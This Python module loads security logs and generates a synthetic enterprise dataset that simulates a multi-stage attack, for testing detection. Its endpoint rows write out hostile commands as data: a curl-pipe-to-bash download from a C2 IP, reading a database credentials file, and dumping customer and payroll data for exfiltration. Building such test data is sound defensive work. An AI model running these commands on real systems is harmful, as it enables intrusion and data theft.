"""
Objective 1: Collect Authentication, Network, Endpoint, and Security-Event Data.

Provides ingestion from CSV/JSON log files as well as a deterministic synthetic
enterprise telemetry generator containing both normal baseline activity and a
multi-stage cyber-attack scenario for reproducible testing.
"""

from __future__ import annotations

import json
from dataclasses import dataclass
from datetime import datetime, timedelta
from pathlib import Path
from typing import Dict, List

import pandas as pd


@dataclass
class CollectedLogs:
    """Container for normalized multi-source security telemetry."""

    auth_events: pd.DataFrame
    network_events: pd.DataFrame
    endpoint_events: pd.DataFrame
    security_events: pd.DataFrame

    def summary(self) -> Dict[str, int]:
        return {
            "auth_events": len(self.auth_events),
            "network_events": len(self.network_events),
            "endpoint_events": len(self.endpoint_events),
            "security_events": len(self.security_events),
            "total_events": (
                len(self.auth_events)
                + len(self.network_events)
                + len(self.endpoint_events)
                + len(self.security_events)
            ),
        }


class SecurityDataCollector:
    """Collects and loads authentication, network, endpoint, and security logs."""

    def __init__(self, data_dir: str | Path = "data") -> None:
        self.data_dir = Path(data_dir)
        self.data_dir.mkdir(parents=True, exist_ok=True)

    def load_logs(self) -> CollectedLogs:
        """Load the four telemetry tables from CSV files in data_dir."""
        required = {
            "auth": self.data_dir / "auth_events.csv",
            "network": self.data_dir / "network_events.csv",
            "endpoint": self.data_dir / "endpoint_events.csv",
            "security": self.data_dir / "security_events.csv",
        }
        missing = [str(p) for p in required.values() if not p.exists()]
        if missing:
            raise FileNotFoundError(
                f"Missing telemetry files: {missing}. Run generate_synthetic_dataset() first."
            )

        return CollectedLogs(
            auth_events=pd.read_csv(required["auth"]),
            network_events=pd.read_csv(required["network"]),
            endpoint_events=pd.read_csv(required["endpoint"]),
            security_events=pd.read_csv(required["security"]),
        )

    def generate_synthetic_dataset(self, overwrite: bool = True) -> CollectedLogs:
        """
        Generate realistic enterprise security logs containing:
          - Normal baseline user, network, and endpoint activity
          - A multi-stage attack chain:
              1. External brute-force & credential compromise (185.220.101.42 -> jsmith -> web-srv-01)
              2. Suspicious process execution (powershell / curl payload on web-srv-01)
              3. Sensitive file access (/etc/shadow & db_creds.env)
              4. Lateral movement over SSH/SMB (web-srv-01 -> db-srv-01 -> fin-srv-01)
              5. Data exfiltration from fin-srv-01 to C2 IP (91.214.124.77)
        """
        base_time = datetime(2026, 11, 30, 8, 0, 0)

        def ts(minutes: float) -> str:
            return (base_time + timedelta(minutes=minutes)).isoformat()

        auth_rows: List[Dict] = [
            # Normal baseline logins
            {"event_id": "AUTH-001", "timestamp": ts(5), "username": "alice", "role": "analyst", "privilege": "standard", "source_ip": "10.0.1.15", "is_internal": True, "target_host": "ws-alice", "service": "workstation-login", "port": 443, "status": "success"},
            {"event_id": "AUTH-002", "timestamp": ts(10), "username": "bob", "role": "developer", "privilege": "standard", "source_ip": "10.0.1.22", "is_internal": True, "target_host": "ws-bob", "service": "ssh", "port": 22, "status": "success"},
            {"event_id": "AUTH-003", "timestamp": ts(14), "username": "bob", "role": "developer", "privilege": "standard", "source_ip": "10.0.1.22", "is_internal": True, "target_host": "app-srv-01", "service": "ssh", "port": 22, "status": "success"},
            {"event_id": "AUTH-004", "timestamp": ts(20), "username": "carol", "role": "dba", "privilege": "admin", "source_ip": "10.0.1.30", "is_internal": True, "target_host": "db-srv-01", "service": "postgres", "port": 5432, "status": "success"},
            {"event_id": "AUTH-005", "timestamp": ts(25), "username": "dave", "role": "finance", "privilege": "standard", "source_ip": "10.0.1.41", "is_internal": True, "target_host": "fin-srv-01", "service": "https", "port": 443, "status": "success"},
            # Attack Stage 1: External brute force & compromised login for jsmith
            {"event_id": "AUTH-006", "timestamp": ts(40), "username": "jsmith", "role": "sysadmin", "privilege": "admin", "source_ip": "185.220.101.42", "is_internal": False, "target_host": "web-srv-01", "service": "ssh", "port": 22, "status": "failed"},
            {"event_id": "AUTH-007", "timestamp": ts(41), "username": "jsmith", "role": "sysadmin", "privilege": "admin", "source_ip": "185.220.101.42", "is_internal": False, "target_host": "web-srv-01", "service": "ssh", "port": 22, "status": "failed"},
            {"event_id": "AUTH-008", "timestamp": ts(42), "username": "jsmith", "role": "sysadmin", "privilege": "admin", "source_ip": "185.220.101.42", "is_internal": False, "target_host": "web-srv-01", "service": "ssh", "port": 22, "status": "success"},
            # Attack Stage 4: Lateral movement authentication
            {"event_id": "AUTH-009", "timestamp": ts(55), "username": "jsmith", "role": "sysadmin", "privilege": "admin", "source_ip": "10.0.2.10", "is_internal": True, "target_host": "db-srv-01", "service": "ssh", "port": 22, "status": "success"},
            {"event_id": "AUTH-010", "timestamp": ts(63), "username": "jsmith", "role": "sysadmin", "privilege": "admin", "source_ip": "10.0.3.20", "is_internal": True, "target_host": "fin-srv-01", "service": "rdp", "port": 3389, "status": "success"},
        ]

        network_rows: List[Dict] = [
            # Normal network traffic
            {"event_id": "NET-001", "timestamp": ts(6), "source_host": "ws-alice", "source_ip": "10.0.1.15", "dest_host": "app-srv-01", "dest_ip": "10.0.2.15", "service": "https", "port": 443, "protocol": "TCP", "bytes_sent": 4200, "is_dest_internal": True, "status": "allowed"},
            {"event_id": "NET-002", "timestamp": ts(15), "source_host": "ws-bob", "source_ip": "10.0.1.22", "dest_host": "app-srv-01", "dest_ip": "10.0.2.15", "service": "ssh", "port": 22, "protocol": "TCP", "bytes_sent": 1850, "is_dest_internal": True, "status": "allowed"},
            {"event_id": "NET-003", "timestamp": ts(21), "source_host": "app-srv-01", "source_ip": "10.0.2.15", "dest_host": "db-srv-01", "dest_ip": "10.0.3.20", "service": "postgres", "port": 5432, "protocol": "TCP", "bytes_sent": 15400, "is_dest_internal": True, "status": "allowed"},
            # Attack traffic: C2 beacon & lateral movement & exfiltration
            {"event_id": "NET-004", "timestamp": ts(46), "source_host": "web-srv-01", "source_ip": "10.0.2.10", "dest_host": "ext-c2-01", "dest_ip": "91.214.124.77", "service": "https", "port": 443, "protocol": "TCP", "bytes_sent": 840, "is_dest_internal": False, "status": "allowed"},
            {"event_id": "NET-005", "timestamp": ts(54), "source_host": "web-srv-01", "source_ip": "10.0.2.10", "dest_host": "db-srv-01", "dest_ip": "10.0.3.20", "service": "ssh", "port": 22, "protocol": "TCP", "bytes_sent": 3900, "is_dest_internal": True, "status": "allowed"},
            {"event_id": "NET-006", "timestamp": ts(62), "source_host": "db-srv-01", "source_ip": "10.0.3.20", "dest_host": "fin-srv-01", "dest_ip": "10.0.4.50", "service": "rdp", "port": 3389, "protocol": "TCP", "bytes_sent": 12400, "is_dest_internal": True, "status": "allowed"},
            {"event_id": "NET-007", "timestamp": ts(72), "source_host": "fin-srv-01", "source_ip": "10.0.4.50", "dest_host": "ext-c2-01", "dest_ip": "91.214.124.77", "service": "https", "port": 443, "protocol": "TCP", "bytes_sent": 58400000, "is_dest_internal": False, "status": "allowed"},
        ]

        endpoint_rows: List[Dict] = [
            # Normal endpoint activity
            {"event_id": "END-001", "timestamp": ts(8), "host": "ws-alice", "username": "alice", "process_name": "chrome.exe", "pid": 2104, "parent_process": "explorer.exe", "parent_pid": 1020, "command_line": "chrome.exe --profile-directory=Default", "file_path": "/home/alice/reports/q3.pdf", "file_sensitivity": "normal", "action": "access"},
            {"event_id": "END-002", "timestamp": ts(16), "host": "app-srv-01", "username": "bob", "process_name": "git", "pid": 4410, "parent_process": "bash", "parent_pid": 4380, "command_line": "git pull origin main", "file_path": "/srv/app/repo/config.yaml", "file_sensitivity": "normal", "action": "access"},
            # Attack Stage 2 & 3: Malicious execution & credential/sensitive file access
            {"event_id": "END-003", "timestamp": ts(44), "host": "web-srv-01", "username": "jsmith", "process_name": "bash", "pid": 8801, "parent_process": "sshd", "parent_pid": 1120, "command_line": "/bin/bash -i", "file_path": "", "file_sensitivity": "normal", "action": "execute"},
            {"event_id": "END-004", "timestamp": ts(45), "host": "web-srv-01", "username": "jsmith", "process_name": "curl", "pid": 8815, "parent_process": "bash", "parent_pid": 8801, "command_line": "curl -s http://91.214.124.77/stage2.sh | bash", "file_path": "/tmp/.cache_upd", "file_sensitivity": "high", "action": "execute"},
            {"event_id": "END-005", "timestamp": ts(50), "host": "web-srv-01", "username": "jsmith", "process_name": "cat", "pid": 8840, "parent_process": "bash", "parent_pid": 8801, "command_line": "cat /etc/app/db_creds.env", "file_path": "/etc/app/db_creds.env", "file_sensitivity": "critical", "action": "access"},
            {"event_id": "END-006", "timestamp": ts(58), "host": "db-srv-01", "username": "jsmith", "process_name": "pg_dump", "pid": 9102, "parent_process": "sshd", "parent_pid": 2201, "command_line": "pg_dump -U postgres customer_records > /tmp/dump.sql", "file_path": "/tmp/dump.sql", "file_sensitivity": "critical", "action": "access"},
            {"event_id": "END-007", "timestamp": ts(68), "host": "fin-srv-01", "username": "jsmith", "process_name": "tar", "pid": 9511, "parent_process": "cmd.exe", "parent_pid": 9400, "command_line": "tar -czf /tmp/payroll_2026.tar.gz /srv/finance/payroll_2026.xlsx", "file_path": "/srv/finance/payroll_2026.xlsx", "file_sensitivity": "critical", "action": "access"},
        ]

        security_rows: List[Dict] = [
            {"event_id": "SEC-001", "timestamp": ts(41), "alert_type": "BruteForceSSH", "severity": "medium", "source_entity": "ip:185.220.101.42", "target_entity": "host:web-srv-01", "description": "Multiple failed SSH logins from external Tor exit IP"},
            {"event_id": "SEC-002", "timestamp": ts(45), "alert_type": "SuspiciousDownloadExec", "severity": "high", "source_entity": "proc:web-srv-01:curl:8815", "target_entity": "ip:91.214.124.77", "description": "Curl piping remote payload to shell"},
            {"event_id": "SEC-003", "timestamp": ts(50), "alert_type": "CredentialFileAccess", "severity": "high", "source_entity": "user:jsmith", "target_entity": "file:web-srv-01:/etc/app/db_creds.env", "description": "Read access to database credentials file"},
            {"event_id": "SEC-004", "timestamp": ts(72), "alert_type": "LargeOutboundExfiltration", "severity": "critical", "source_entity": "host:fin-srv-01", "target_entity": "ip:91.214.124.77", "description": "58.4 MB outbound transfer to known C2 IP"},
        ]

        logs = CollectedLogs(
            auth_events=pd.DataFrame(auth_rows),
            network_events=pd.DataFrame(network_rows),
            endpoint_events=pd.DataFrame(endpoint_rows),
            security_events=pd.DataFrame(security_rows),
        )

        if overwrite or not (self.data_dir / "auth_events.csv").exists():
            logs.auth_events.to_csv(self.data_dir / "auth_events.csv", index=False)
            logs.network_events.to_csv(self.data_dir / "network_events.csv", index=False)
            logs.endpoint_events.to_csv(self.data_dir / "endpoint_events.csv", index=False)
            logs.security_events.to_csv(self.data_dir / "security_events.csv", index=False)
            with open(self.data_dir / "metadata.json", "w", encoding="utf-8") as f:
                json.dump(logs.summary(), f, indent=2)

        return logs
